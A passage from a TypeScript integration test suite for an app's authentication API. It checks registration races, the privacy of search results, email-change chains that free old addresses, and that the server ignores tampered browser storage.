              name: `${rw.name} User 1`,
            }),
            request(server).post('/api/auth/register-init').send({
              username: raceUser,
              email: raceEmail,
              password: 'Pass#RaceSecure2026!',
              name: `${rw.name} User 2`,
            }),
          ]);

          // Exactly one should succeed (200/201) and the duplicate must be rejected (400/409)
          const statuses = [reg1.status, reg2.status].sort();
          expect([200, 201]).toContain(statuses[0]);
          expect(statuses[1]).toBe(409);
        }
      });

      test('Invariant 3: User Search Boundary & Privacy Shield across 4 Ways (/api/users/search)', async () => {
        // 1. Boundary checks: empty, short (< 2 chars), and whitespace queries return safe empty array
        const emptyRes = await request(server).get('/api/users/search?q=');
        expect(emptyRes.status).toBe(200);
        expect(emptyRes.body.success).toBe(true);
        expect(emptyRes.body.users).toEqual([]);

        const shortResA = await request(server).get('/api/users/search?q=a');
        expect(shortResA.status).toBe(200);
        expect(shortResA.body.success).toBe(true);
        expect(shortResA.body.users).toEqual([]);

        const shortResZ = await request(server).get('/api/users/search?q=z');
        expect(shortResZ.status).toBe(200);
        expect(shortResZ.body.success).toBe(true);
        expect(shortResZ.body.users).toEqual([]);

        const whitespaceRes = await request(server).get('/api/users/search?q=%20%20');
        expect(whitespaceRes.status).toBe(200);
        expect(whitespaceRes.body.success).toBe(true);
        expect(whitespaceRes.body.users).toEqual([]);

        const nonExistentRes = await request(server).get('/api/users/search?q=nonexistent_xyz_ghost_9999');
        expect(nonExistentRes.status).toBe(200);
        expect(nonExistentRes.body.success).toBe(true);
        expect(nonExistentRes.body.users).toEqual([]);

        // 2. Comprehensive Privacy & Search Verification across all 4 Ways Matrix participants
        const searchParticipants = [
          { way: 'WAY 1 (Online User A)', username: regAUser.username },
          { way: 'WAY 2 (Sub-Account User A)', username: subAAcc.username },
          { way: 'WAY 3 (Online User B)', username: regBUser.username },
          { way: 'WAY 4 (Sub-Account User B)', username: subBAcc.username },
        ];

        for (const p of searchParticipants) {
          // Padded uppercase query must match target user
          const paddedRes = await request(server).get(`/api/users/search?q=${encodeURIComponent('   ' + p.username.toUpperCase() + '   ')}`);
          expect(paddedRes.status).toBe(200);
          expect(Array.isArray(paddedRes.body.users)).toBe(true);
          const matched = paddedRes.body.users.find((u: any) => u.username.toLowerCase() === p.username.toLowerCase());
          expect(matched).toBeDefined();

          // Strict privacy verification: No secret fields leaked in search results
          expect(matched.passwordHash).toBeUndefined();
          expect(matched.password).toBeUndefined();
          expect(matched.pinCode).toBeUndefined();
          expect(matched.patternPath).toBeUndefined();
          expect(matched.secretVault).toBeUndefined();
          expect(matched.tempOtp).toBeUndefined();
        }
      });

      test('Invariant 4: Multi-Hop Email Change Chain (Email 1 -> Email 2 -> Email 3) frees intermediate Email 2 for new AccountList registration (Server + Client Registries)', async () => {
        const chainTs = Date.now();
        const user1 = `chain_u1_${chainTs}`;
        const user2 = `chain_u2_${chainTs}`;
        const email1 = `chain.one.${chainTs}@gmail.com`;
        const email2 = `chain.two.${chainTs}@gmail.com`;
        const email3 = `chain.three.${chainTs}@gmail.com`;
        const password = 'Password123!';

        // 1. Register new account with Email 1
        const reg1 = await request(server)
          .post('/api/auth/register-init')
          .send({ username: user1, email: email1, password, name: 'Chain User One' });
        expect([200, 201]).toContain(reg1.status);
        expect(reg1.body.success).toBe(true);
        const u1Id = reg1.body.user.id;

        // Seed local registries & accounts list to mirror real browser state
        saveRegisteredUser(reg1.body.user, password);
        saveLocalCredential(email1, password, reg1.body.user);
        storageService.createAccount({
          id: u1Id,
          name: 'Chain User One',
          username: user1,
          email: email1,
          avatarColor: 'from-emerald-500 to-teal-600',
          mode: 'ONLINE',
          emailVerified: false,
        });
        await request(server).post('/api/sync/accounts').send({
          userId: u1Id,
          accounts: storageService.getAccounts(),
        });

        // 2. Change Gmail from Email 1 -> Email 2
        const otpReq12 = await request(server)
          .post('/api/auth/send-email-change-otp')
          .set('x-bypass-cooldown', 'true')
          .send({ userId: u1Id, currentEmail: email1, newEmail: email2, username: user1, isUnverified: true });
        expect(otpReq12.body.success).toBe(true);
        const otp12 = await fetchTestOtp(email2, otpReq12.body?.code);
        expect(otp12).toBeTruthy();

        const ver12 = await request(server)
          .post('/api/auth/verify-email-change')
          .send({ userId: u1Id, otp: otp12, currentEmail: email1, newEmail: email2, username: user1 });
        expect(ver12.status).toBe(200);
        expect(ver12.body.success).toBe(true);
        expect(ver12.body.user.email).toBe(email2);

        freeEmailFromLocalRegistries(email1, email2, u1Id, user1);
        saveRegisteredUser(ver12.body.user, password);
        saveLocalCredential(email2, password, ver12.body.user);
        storageService.updateAccount(u1Id, {
          email: email2,
          emailVerified: Boolean(ver12.body.user.emailVerified),
          mode: ver12.body.user.emailVerified ? 'ONLINE' : 'ONLINE',
        });
        await request(server).post('/api/sync/accounts').send({
          userId: u1Id,
          accounts: storageService.getAccounts(),
        });

        // 3. Change Gmail from Email 2 -> Email 3 (without relying on stale currentEmail)
        const otpReq23 = await request(server)
          .post('/api/auth/send-email-change-otp')
          .set('x-bypass-cooldown', 'true')
          .send({ userId: u1Id, newEmail: email3, username: user1, isUnverified: false });
        expect(otpReq23.body.success).toBe(true);
        // Server must recognize authoritative Email 2 (NOT overwrite back to stale Email 1)
        expect(otpReq23.body.currentEmail).toBe(email2);
        const otp23 = await fetchTestOtp(email3, otpReq23.body?.code) || await fetchTestOtp(email2);
        expect(otp23).toBeTruthy();

        const ver23 = await request(server)
          .post('/api/auth/verify-email-change')
          .send({ userId: u1Id, otp: otp23, newEmail: email3, username: user1 });
        expect(ver23.status).toBe(200);
        expect(ver23.body.success).toBe(true);
        expect(ver23.body.user.email).toBe(email3);

        // Even if an in-flight stale /api/sync/accounts arrives carrying intermediate email2 (or email1),
        // it must NEVER revert u1's server email from email3 back to email2!
        const staleSyncRes = await request(server).post('/api/sync/accounts').send({
          userId: u1Id,
          accounts: [{ id: u1Id, name: 'Chain User One', username: user1, email: email2, mode: 'ONLINE', emailVerified: true }],
        });
        expect(staleSyncRes.status).toBe(200);

        // Assert IMMEDIATELY (before any follow-up email3 sync!) that u1 is STILL on email3 and email2 is 100% available
        const meAfterStaleSync = await request(server).get(`/api/auth/me?userId=${encodeURIComponent(u1Id)}`);
        expect(meAfterStaleSync.status).toBe(200);
        expect(meAfterStaleSync.body.user.email).toBe(email3);

        const availImmediatelyAfterStaleSync = await request(server)
          .post('/api/auth/check-availability')
          .send({ username: user2, email: email2 });
        expect(availImmediatelyAfterStaleSync.status).toBe(200);
        expect(availImmediatelyAfterStaleSync.body.emailTaken).toBe(false);

        const getAccsAfterStaleSync = await request(server)
          .post('/api/sync/get-accounts')
          .send({ userId: u1Id });
        expect(getAccsAfterStaleSync.status).toBe(200);
        expect(getAccsAfterStaleSync.body.accounts.find((a: any) => a.id === u1Id)?.email).toBe(email3);

        const resolveFreedEmail2 = await request(server).get(`/api/auth/resolve-identifier?identifier=${encodeURIComponent(email2)}`);
        expect(resolveFreedEmail2.status).toBe(404);

        // Local cleanup even if caller initially passed stale email1
        freeEmailFromLocalRegistries(email1, email3, u1Id, user1);
        if (ver23.body.retiredOldEmail) {
          freeEmailFromLocalRegistries(ver23.body.retiredOldEmail, email3, u1Id, user1);
        }
        saveRegisteredUser(ver23.body.user, password);
        storageService.updateAccount(u1Id, {
          email: email3,
          emailVerified: Boolean(ver23.body.user.emailVerified),
          mode: ver23.body.user.emailVerified ? 'ONLINE' : 'ONLINE',
        });
        await request(server).post('/api/sync/accounts').send({
          userId: u1Id,
          accounts: storageService.getAccounts(),
        });

        // 4. Verify Email 2 is 100% freed locally AND on server (both exact and canonical dotless Gmail variant)
        expect(findLocalRegisteredUser(email2)).toBeNull();
        expect(getRegisteredUsersList().some((r) => r.user?.email === email2)).toBe(false);
        expect(storageService.getAccounts().some((a) => a.email === email2)).toBe(false);

        // 4b. Simulate legacy browser localStorage where Email 2 was stuck from BEFORE the fix, and verify reconcileLocalUserRegistries auto-heals it
        const rawReg = JSON.parse(localStorage.getItem('fairshare_registered_users_registry_v2') || '{}');
        rawReg[email2] = { user: { ...ver23.body.user, email: email2 }, passwordHash: password };
        localStorage.setItem('fairshare_registered_users_registry_v2', JSON.stringify(rawReg));
        localStorage.setItem(
          'fairshare_user_accounts_v1',
          JSON.stringify([{ id: u1Id, name: 'Chain User One', username: user1, email: email2, mode: 'ONLINE', emailVerified: true }])
        );
        expect(findLocalRegisteredUser(email2)).not.toBeNull(); // Before reconciliation, legacy stale entry exists
        reconcileLocalUserRegistries([ver23.body.user]);
        expect(findLocalRegisteredUser(email2)).toBeNull(); // Self-healed!
        expect(storageService.getAccounts().some((a) => a.email === email2)).toBe(false);
        expect(storageService.getAccounts().find((a) => a.id === u1Id)?.email).toBe(email3);

        const avail2 = await request(server)
          .post('/api/auth/check-availability')
          .send({ username: user2, email: email2 });
        expect(avail2.status).toBe(200);
        expect(avail2.body.usernameTaken).toBe(false);
        expect(avail2.body.emailTaken).toBe(false);

        const avail2Canon = await request(server)
          .post('/api/auth/check-availability')
          .send({ username: user2, email: `chaintwo${chainTs}@gmail.com` });
        expect(avail2Canon.status).toBe(200);
        expect(avail2Canon.body.emailTaken).toBe(false);

        // 5. Register a brand-new account from Accounts List using Email 2!
        const reg2 = await request(server)
          .post('/api/auth/register-init')
          .send({ username: user2, email: email2, password, name: 'Chain User Two' });
        expect([200, 201]).toContain(reg2.status);
        expect(reg2.body.success).toBe(true);
        expect(reg2.body.user.email).toBe(email2);
        expect(reg2.body.user.username).toBe(user2);

        // 6. If u1 attempts to pass stale currentEmail=email2 (now owned by user2), server blocks cross-account identifier with 403;
        // then u1 changes Email 3 -> Email 4 using its authoritative email3 and User Two (email2) MUST remain 100% untouched!
        const email4 = `chain.four.${chainTs}@gmail.com`;
        const blockedStaleCrossReq = await request(server)
          .post('/api/auth/send-email-change-otp')
          .set('x-bypass-cooldown', 'true')
          .send({ userId: u1Id, currentEmail: email2, newEmail: email4, username: user1, isUnverified: false });
        expect(blockedStaleCrossReq.status).toBe(403);

        const otpReq34 = await request(server)
          .post('/api/auth/send-email-change-otp')
          .set('x-bypass-cooldown', 'true')
          .send({ userId: u1Id, currentEmail: email3, newEmail: email4, username: user1, isUnverified: false });
        expect(otpReq34.body.success).toBe(true);
        expect(otpReq34.body.currentEmail).toBe(email3);
        const otp34 = await fetchTestOtp(email4, otpReq34.body?.code) || await fetchTestOtp(email3);
        const ver34 = await request(server)
          .post('/api/auth/verify-email-change')
          .send({ userId: u1Id, otp: otp34, currentEmail: email3, newEmail: email4, username: user1 });
        expect(ver34.status).toBe(200);
        expect(ver34.body.user.email).toBe(email4);

        const loginUser2AfterU1Hop4 = await request(server)
          .post('/api/auth/login')
          .send({ identifier: email2, password });
        expect(loginUser2AfterU1Hop4.status).toBe(200);
        expect(loginUser2AfterU1Hop4.body.user.username).toBe(user2);
      });

      test('Invariant 5: Server-Only Authority — Email Change, Availability, Identifier Resolution, Registration & Login ignore poisoned or wiped localStorage', async () => {
        const srvTs = Date.now() + 77;
        const uPrimary = `srv_only_u1_${srvTs}`;
        const uSecond = `srv_only_u2_${srvTs}`;
        const em1 = `srv.one.${srvTs}@gmail.com`;
        const em2 = `srv.two.${srvTs}@gmail.com`;
        const em3 = `srv.three.${srvTs}@gmail.com`;
        const pwd = 'Password123!';

        // Spin up ephemeral local HTTP listener if running against Express app in-process so apiService fetch('/api/...') hits the real server
        let httpListener: any = null;
        let baseUrl = typeof server === 'string' ? server : '';
        const origFetch = global.fetch;
        if (!baseUrl) {
          await new Promise<void>((resolve) => {
            httpListener = (app as any).listen(0, '127.0.0.1', () => {
              const addr = httpListener.address();
              baseUrl = `http://127.0.0.1:${addr.port}`;
              resolve();
            });
          });
        }
        (global as any).fetch = (input: any, init?: any) => {
          const urlStr = typeof input === 'string' ? input : String(input?.url || input);
          const resolvedUrl = urlStr.startsWith('/') ? `${baseUrl}${urlStr}` : urlStr;
          return origFetch(resolvedUrl, init);
        };

        try {
          // 1. Poison localStorage BEFORE registration claiming uPrimary and em1 already exist locally!
          localStorage.setItem(
            'fairshare_registered_users_registry_v2',
            JSON.stringify({
              [uPrimary]: { user: { id: 'ghost_1', username: uPrimary, email: em1, name: 'Ghost' }, password: 'WrongPassword999!' },
              [em1]: { user: { id: 'ghost_1', username: uPrimary, email: em1, name: 'Ghost' }, password: 'WrongPassword999!' },
              [em2]: { user: { id: 'ghost_2', username: 'ghost_two', email: em2, name: 'Ghost Two' }, password: 'WrongPassword999!' },
            })
          );
          localStorage.setItem(
            'fairshare_user_accounts_v1',
            JSON.stringify([
              { id: 'ghost_1', name: uPrimary, username: uPrimary, email: em1, mode: 'ONLINE', emailVerified: true },
              { id: 'ghost_2', name: 'Ghost Two', username: 'ghost_two', email: em2, mode: 'ONLINE', emailVerified: true },
            ])
          );

          // 2. apiService.checkAvailability MUST ignore poisoned localStorage and report server truth (available!)
          const availBefore = await apiService.checkAvailability({ username: uPrimary, email: em1 });
          expect(availBefore.serverVerified).toBe(true);
          expect(availBefore.usernameTaken).toBe(false);
          expect(availBefore.emailTaken).toBe(false);

          // 3. apiService.registerInit MUST succeed on server despite poisoned localStorage
          const regRes = await apiService.registerInit({
            username: uPrimary,
            email: em1,
            password: pwd,
            name: 'Server Only Primary',
          });
          expect(regRes.success).toBe(true);
          expect(regRes.user?.email).toBe(em1);
          const primaryId = regRes.user!.id;

          // 4. Wipe localStorage completely (0 local state!) and run Email 1 -> Email 2 -> Email 3 purely via apiService + Server!
          localStorage.clear();
          await request(server).post('/api/test/reset');

          const send12 = await apiService.sendEmailChangeOtp({
            userId: primaryId,
            newEmail: em2,
            username: uPrimary,
            currentPassword: pwd,
            isUnverified: true,
          });
          expect(send12.success).toBe(true);
          const code12 = await fetchTestOtp(em2, send12.code);
          const ver12 = await apiService.verifyEmailChange({
            userId: primaryId,
            otp: code12,
            newEmail: em2,
            username: uPrimary,
          });
          expect(ver12.success).toBe(true);
          expect(ver12.user?.email).toBe(em2);

          // Poison localStorage AGAIN with em1 as uPrimary's email and em3 as taken by a ghost user, then change em2 -> em3!
          await request(server).post('/api/test/reset');
          localStorage.setItem(
            'fairshare_registered_users_registry_v2',
            JSON.stringify({
              [uPrimary]: { user: { id: primaryId, username: uPrimary, email: em1, name: 'Stale Local' } },
              [em3]: { user: { id: 'ghost_3', username: 'ghost_three', email: em3, name: 'Ghost Three' } },
            })
          );

          // apiService.resolveIdentifier MUST return server's em2, NOT poisoned localStorage's em1!
          const resolvedMid = await apiService.resolveIdentifier(uPrimary);
          expect(resolvedMid?.email).toBe(em2);

          const send23 = await apiService.sendEmailChangeOtp({
            userId: primaryId,
            newEmail: em3,
            username: uPrimary,
            isUnverified: false,
          });
          expect(send23.success).toBe(true);
          expect(send23.currentEmail).toBe(em2);
          const code23 = await fetchTestOtp(em3, send23.code) || await fetchTestOtp(em2);
          const ver23 = await apiService.verifyEmailChange({
            userId: primaryId,
            otp: code23,
            newEmail: em3,
            username: uPrimary,
          });
          expect(ver23.success).toBe(true);
          expect(ver23.user?.email).toBe(em3);

          // 5. Poison localStorage claiming freed intermediate em2 is STILL owned by uPrimary, then register uSecond with em2 via apiService!
          localStorage.setItem(
            'fairshare_user_accounts_v1',
            JSON.stringify([{ id: primaryId, name: 'Primary', username: uPrimary, email: em2, mode: 'ONLINE', emailVerified: true }])
          );
          const regSecond = await apiService.registerInit({
            username: uSecond,
            email: em2,
            password: pwd,
            name: 'Server Only Second',
          });
          expect(regSecond.success).toBe(true);
          expect(regSecond.user?.email).toBe(em2);

          // 6. Poison localStorage with fake password for uPrimary and verify apiService.login NEVER falls back to localStorage when server rejects!
          localStorage.setItem(
            'fairshare_registered_users_registry_v2',
            JSON.stringify({
              [uPrimary]: { user: { id: primaryId, username: uPrimary, email: em3, name: 'Primary' }, password: 'FakeLocalPassword123!' },
            })
          );
          const rejectedLogin = await apiService.login({
            identifier: uPrimary,
            password: 'FakeLocalPassword123!',
          });
          expect(rejectedLogin.success).toBe(false);
        } finally {
          (global as any).fetch = origFetch;
          if (httpListener) {
            await new Promise<void>((resolve) => httpListener.close(() => resolve()));
          }
        }
      });
    });

    describe('Invariant 6: 7-Hop Sequential Email Chain (1 -> 2 -> ... -> 7) Full Reuse Matrix Across Both Account Origins', () => {
      it('Origin A (New Account / AuthScreen): hops 1 -> 2 -> 3 -> 4 -> 5 -> 6 -> 7 without reset and allows reusing 1..6 for email changes, new registrations, and Accounts List creations', async () => {
        const sfx7a = `${Date.now().toString().slice(-6)}7a`;
        const pwd = 'Chain7A#Pass!2026';
        const emails = Array.from({ length: 7 }, (_, i) => `hop7a_e${i + 1}_${sfx7a}@gmail.com`);
        const mainUsername = `hop7a_main_${sfx7a}`;

        // 1. Create account from New Account (register-init) with Email 1
        const regMain = await request(server).post('/api/auth/register-init').send({
          username: mainUsername,
          email: emails[0],
          password: pwd,
          name: 'Seven Hop Main',
        });
        expect([200, 201]).toContain(regMain.status);
        const mainId = regMain.body.user.id;

        // 2. Sequentially hop 1 -> 2 -> 3 -> 4 -> 5 -> 6 -> 7 WITHOUT /api/test/reset between hops
        for (let step = 0; step < 6; step++) {
          const fromEmail = emails[step];
          const toEmail = emails[step + 1];
          const isUnverified = step === 0; // step 0 is unverified, subsequent steps become verified via OTP

          const sendRes = await request(server)
            .post('/api/auth/send-email-change-otp')
            .set('x-bypass-cooldown', 'true')
            .send({
              userId: mainId,
              currentEmail: fromEmail,
              newEmail: toEmail,
              username: mainUsername,
              isUnverified,
            });
          expect(sendRes.status).toBe(200);
          expect(sendRes.body.success).toBe(true);

          const otp = (await fetchTestOtp(toEmail, sendRes.body?.code)) || (await fetchTestOtp(fromEmail));
          expect(otp).toBeTruthy();

          const verRes = await request(server).post('/api/auth/verify-email-change').send({
            userId: mainId,
            otp,
            currentEmail: fromEmail,
            newEmail: toEmail,
            username: mainUsername,
          });
          expect(verRes.status).toBe(200);
          expect(verRes.body.success).toBe(true);
          expect(verRes.body.user.email).toBe(toEmail);

          // Simulate stale client accounts sync attempting to push an older vacated email
          await request(server).post('/api/sync/accounts').send({
            userId: mainId,
            accounts: [{ id: mainId, name: 'Seven Hop Main', username: mainUsername, email: emails[0], mode: 'ONLINE', emailVerified: true }],
          });
        }

        // 3. Verify Email 7 is taken while ALL vacated Emails 1..6 are 100% free on the server
        const check7 = await request(server).post('/api/auth/check-availability').send({ email: emails[6] });
        expect(check7.body.emailTaken).toBe(true);

        for (let i = 0; i < 6; i++) {
          const avail = await request(server).post('/api/auth/check-availability').send({ email: emails[i] });
          expect(avail.body.emailTaken).toBe(false);
        }

        // 4A. Reuse Email 1 in a brand-new registration from AuthScreen ("حساب جديد")
        const regWith1 = await request(server).post('/api/auth/register-init').send({
          username: `newreg_e1_${sfx7a}`,
          email: emails[0],
          password: pwd,
          name: 'New Reg Using 1',
        });
        expect([200, 201]).toContain(regWith1.status);
        expect(regWith1.body.user.email).toBe(emails[0]);

        // 4B. Reuse Email 2 in a brand-new account from Accounts List ("قائمة الحسابات")
        const syncList2 = await request(server).post('/api/sync/accounts').send({
          userId: mainId,
          accounts: [
            { id: mainId, name: 'Seven Hop Main', username: mainUsername, email: emails[6], mode: 'ONLINE', emailVerified: true },
            { id: `acclist_e2_${sfx7a}`, name: 'Accounts List Using 2', username: `acclist_e2_${sfx7a}`, email: emails[1], password: pwd, mode: 'ONLINE', emailVerified: false },
          ],
        });
        expect(syncList2.status).toBe(200);

        // 4C. Change another New-Account user's email to vacated Email 3
        const otherReg = await request(server).post('/api/auth/register-init').send({
          username: `other_reg_${sfx7a}`,
          email: `other_init_${sfx7a}@gmail.com`,
          password: pwd,
          name: 'Other Reg User',
        });
        expect([200, 201]).toContain(otherReg.status);
        const sendTo3 = await request(server).post('/api/auth/send-email-change-otp').send({
          userId: otherReg.body.user.id,
          currentEmail: `other_init_${sfx7a}@gmail.com`,
          newEmail: emails[2],
          username: `other_reg_${sfx7a}`,
          isUnverified: true,
        });
        expect(sendTo3.status).toBe(200);
        const otpTo3 = await fetchTestOtp(emails[2], sendTo3.body?.code);
        const verTo3 = await request(server).post('/api/auth/verify-email-change').send({
          userId: otherReg.body.user.id,
          otp: otpTo3,
          currentEmail: `other_init_${sfx7a}@gmail.com`,
          newEmail: emails[2],
          username: `other_reg_${sfx7a}`,
        });
        expect(verTo3.status).toBe(200);
        expect(verTo3.body.user.email).toBe(emails[2]);

        // 4D. Change an Accounts-List sub-account's email to vacated Email 4
        const subHolderId = `sub_holder_${sfx7a}`;
        await request(server).post('/api/sync/accounts').send({
          userId: `owner_holder_${sfx7a}`,
          accounts: [{ id: subHolderId, name: 'Sub Holder', username: `sub_h_${sfx7a}`, email: `sub_init_${sfx7a}@gmail.com`, password: pwd, mode: 'ONLINE' }],
        });
        const sendTo4 = await request(server).post('/api/auth/send-email-change-otp').send({
          userId: subHolderId,
          currentEmail: `sub_init_${sfx7a}@gmail.com`,
          newEmail: emails[3],
          username: `sub_h_${sfx7a}`,
          isUnverified: true,
        });
        expect(sendTo4.status).toBe(200);
        const otpTo4 = await fetchTestOtp(emails[3], sendTo4.body?.code);
        const verTo4 = await request(server).post('/api/auth/verify-email-change').send({
          userId: subHolderId,
          otp: otpTo4,
          currentEmail: `sub_init_${sfx7a}@gmail.com`,
          newEmail: emails[3],
          username: `sub_h_${sfx7a}`,
        });
        expect(verTo4.status).toBe(200);
        expect(verTo4.body.user.email).toBe(emails[3]);

        // 4E. Boomerang: Change the SAME account's email back from 7 -> 5, and then 5 -> 6!
        for (const [curE, backE] of [[emails[6], emails[4]], [emails[4], emails[5]]]) {
          const sendBack = await request(server).post('/api/auth/send-email-change-otp').send({
            userId: mainId,
            currentEmail: curE,
            newEmail: backE,
            username: mainUsername,
            isUnverified: false,
          });
          expect(sendBack.status).toBe(200);
          const otpBack = (await fetchTestOtp(curE, sendBack.body?.code)) || (await fetchTestOtp(backE));
          const verBack = await request(server).post('/api/auth/verify-email-change').send({
            userId: mainId,
            otp: otpBack,
            currentEmail: curE,
            newEmail: backE,
            username: mainUsername,
          });
          expect(verBack.status).toBe(200);
          expect(verBack.body.user.email).toBe(backE);
        }

        // Sync updated accounts list and confirm server /api/auth/me retains Email 6 and frees Email 7 & Email 5
        await request(server).post('/api/sync/accounts').send({
          userId: mainId,
          accounts: [{ id: mainId, name: 'Seven Hop Main', username: mainUsername, email: emails[5], mode: 'ONLINE', emailVerified: true }],
        });
        const meRes = await request(server).get(`/api/auth/me?userId=${encodeURIComponent(mainId)}`);
        expect(meRes.status).toBe(200);
        expect(meRes.body.user.email).toBe(emails[5]);

        const checkFreed7 = await request(server).post('/api/auth/check-availability').send({ email: emails[6] });
        const checkFreed5 = await request(server).post('/api/auth/check-availability').send({ email: emails[4] });
        expect(checkFreed7.body.emailTaken).toBe(false);
        expect(checkFreed5.body.emailTaken).toBe(false);
      });

      it('Origin B (Accounts List / قائمة الحسابات): sub-account hops 1 -> 2 -> 3 -> 4 -> 5 -> 6 -> 7 without reset and allows reusing 1..6 across all 4 permutations', async () => {
        const sfx7b = `${Date.now().toString().slice(-6)}7b`;
        const pwd = 'Chain7B#Pass!2026';
        const subEmails = Array.from({ length: 7 }, (_, i) => `hop7b_e${i + 1}_${sfx7b}@gmail.com`);
        const parentUsername = `hop7b_par_${sfx7b}`;
        const parentInitEmail = `hop7b_par_init_${sfx7b}@gmail.com`;
        const subUsername = `hop7b_sub_${sfx7b}`;

        // 1. Register Parent Account, then create Sub-Account from Accounts List with Email 1
        const regParent = await request(server).post('/api/auth/register-init').send({
          username: parentUsername,
          email: parentInitEmail,
          password: pwd,
          name: 'Parent Owner 7B',
        });
        expect([200, 201]).toContain(regParent.status);
        const parentId = regParent.body.user.id;

        const subId = `acc_sub_7b_${sfx7b}`;
        const syncInit7B = await request(server).post('/api/sync/accounts').send({
          userId: parentId,
          accounts: [
            { id: parentId, name: 'Parent Owner 7B', username: parentUsername, email: parentInitEmail, mode: 'ONLINE', emailVerified: false },
            { id: subId, name: 'Sub Account 7B', username: subUsername, email: subEmails[0], password: pwd, mode: 'ONLINE', emailVerified: false },
          ],
        });
        expect(syncInit7B.status).toBe(200);

        // 2. Sub-Account sequentially hops 1 -> 2 -> 3 -> 4 -> 5 -> 6 -> 7 WITHOUT /api/test/reset between hops
        for (let step = 0; step < 6; step++) {
          const fromEmail = subEmails[step];
          const toEmail = subEmails[step + 1];
          const isUnverified = step === 0;

          const sendRes = await request(server)
            .post('/api/auth/send-email-change-otp')
            .set('x-bypass-cooldown', 'true')
            .send({
              userId: subId,
              currentEmail: fromEmail,
              newEmail: toEmail,
              username: subUsername,
              isUnverified,
            });
          expect(sendRes.status).toBe(200);
          expect(sendRes.body.success).toBe(true);

          const otp = (await fetchTestOtp(toEmail, sendRes.body?.code)) || (await fetchTestOtp(fromEmail));
          expect(otp).toBeTruthy();

          const verRes = await request(server).post('/api/auth/verify-email-change').send({
            userId: subId,
            otp,
            currentEmail: fromEmail,
            newEmail: toEmail,
            username: subUsername,
          });
          expect(verRes.status).toBe(200);
          expect(verRes.body.success).toBe(true);
          expect(verRes.body.user.email).toBe(toEmail);
        }

        // 3. Sub-Account's active Email 7 MUST be marked taken even for Parent Account, while 1..6 are 100% free!
        const parentCheckSub7 = await request(server).post('/api/auth/check-availability').send({
          email: subEmails[6],
          userId: parentId,
          username: parentUsername,
          currentEmail: parentInitEmail,
          excludeEmail: parentInitEmail,
        });
        expect(parentCheckSub7.body.emailTaken).toBe(true);

        for (let i = 0; i < 6; i++) {
          const avail = await request(server).post('/api/auth/check-availability').send({ email: subEmails[i] });
          expect(avail.body.emailTaken).toBe(false);
        }

        // 4A. Reuse Email 1 in a brand-new registration from AuthScreen ("حساب جديد")
        const newReg1 = await request(server).post('/api/auth/register-init').send({
          username: `newreg_7b1_${sfx7b}`,
          email: subEmails[0],
          password: pwd,
          name: 'New Reg From Sub 1',
        });
        expect([200, 201]).toContain(newReg1.status);

        // 4B. Reuse Email 2 in a brand-new account from Accounts List ("قائمة الحسابات")
        const syncList2 = await request(server).post('/api/sync/accounts').send({
          userId: parentId,
          accounts: [
            { id: parentId, name: 'Parent Owner 7B', username: parentUsername, email: parentInitEmail, mode: 'ONLINE', emailVerified: false },
            { id: subId, name: 'Sub Account 7B', username: subUsername, email: subEmails[6], mode: 'ONLINE', emailVerified: true },
            { id: `newlist_7b2_${sfx7b}`, name: 'New List From Sub 2', username: `newlist_7b2_${sfx7b}`, email: subEmails[1], password: pwd, mode: 'ONLINE', emailVerified: false },
          ],
        });
        expect(syncList2.status).toBe(200);

        // 4C. Parent Account changes its email to vacated Sub-Account Email 3
        const sendParTo3 = await request(server).post('/api/auth/send-email-change-otp').send({
          userId: parentId,
          currentEmail: parentInitEmail,
          newEmail: subEmails[2],
          username: parentUsername,
          isUnverified: true,
        });
        expect(sendParTo3.status).toBe(200);
        const otpParTo3 = await fetchTestOtp(subEmails[2], sendParTo3.body?.code);
        const verParTo3 = await request(server).post('/api/auth/verify-email-change').send({
          userId: parentId,
          otp: otpParTo3,
          currentEmail: parentInitEmail,
          newEmail: subEmails[2],
          username: parentUsername,
        });
        expect(verParTo3.status).toBe(200);
        expect(verParTo3.body.user.email).toBe(subEmails[2]);

        // 4D. Another sub-account changes its email to vacated Email 4
        const subOther = await request(server).post('/api/auth/register-init').send({
          username: `sub_oth_${sfx7b}`,
          email: `sub_oth_init_${sfx7b}@gmail.com`,
          password: pwd,
          name: 'Other Sub 7B',
        });
        expect([200, 201]).toContain(subOther.status);
        const sendSubTo4 = await request(server).post('/api/auth/send-email-change-otp').send({
          userId: subOther.body.user.id,
          currentEmail: `sub_oth_init_${sfx7b}@gmail.com`,
          newEmail: subEmails[3],
          username: `sub_oth_${sfx7b}`,
          isUnverified: true,
        });
        expect(sendSubTo4.status).toBe(200);
        const otpSubTo4 = await fetchTestOtp(subEmails[3], sendSubTo4.body?.code);
        const verSubTo4 = await request(server).post('/api/auth/verify-email-change').send({
          userId: subOther.body.user.id,
          otp: otpSubTo4,
          currentEmail: `sub_oth_init_${sfx7b}@gmail.com`,
          newEmail: subEmails[3],
          username: `sub_oth_${sfx7b}`,
        });
        expect(verSubTo4.status).toBe(200);
        expect(verSubTo4.body.user.email).toBe(subEmails[3]);

        // 4E. Boomerang: Sub-Account S itself switches back 7 -> 5 and then 5 -> 6!
        for (const [curE, backE] of [[subEmails[6], subEmails[4]], [subEmails[4], subEmails[5]]]) {
          const sendBack = await request(server).post('/api/auth/send-email-change-otp').send({
            userId: subId,
            currentEmail: curE,
            newEmail: backE,
            username: subUsername,
            isUnverified: false,
          });
          expect(sendBack.status).toBe(200);
          const otpBack = (await fetchTestOtp(curE, sendBack.body?.code)) || (await fetchTestOtp(backE));
          const verBack = await request(server).post('/api/auth/verify-email-change').send({
            userId: subId,
            otp: otpBack,
            currentEmail: curE,
            newEmail: backE,
            username: subUsername,
          });
          expect(verBack.status).toBe(200);
          expect(verBack.body.user.email).toBe(backE);
        }
      });
    });

    describe('Invariant 7: The Exact 1 -> 2 -> 3 Sequential Email Hop & Full 4-Way Reuse Suite Across Both Account Origins', () => {
      it('Origin A (New Account / AuthScreen): Hops 1 -> 2 -> 3, then verifies Email 2 reuse across all 4 ways (Accounts List creation, New Reg, Email Change, and Boomerang)', async () => {
        const sfx = `${Date.now().toString().slice(-6)}7a`;
        const pwd = 'TestPass#123!2026';
        const e1 = `test_hop123_a1_${sfx}@gmail.com`;
        const e2 = `test_hop123_a2_${sfx}@gmail.com`;
        const e3 = `test_hop123_a3_${sfx}@gmail.com`;
        const mainUser = `hop123_main_${sfx}`;

        // 1. Create account from New Account (AuthScreen) with Email 1
        const reg1 = await request(server).post('/api/auth/register-init').send({
          username: mainUser,
          email: e1,
          password: pwd,
          name: 'Origin A Main',
        });
        expect([200, 201]).toContain(reg1.status);
        const mainId = reg1.body.user.id;

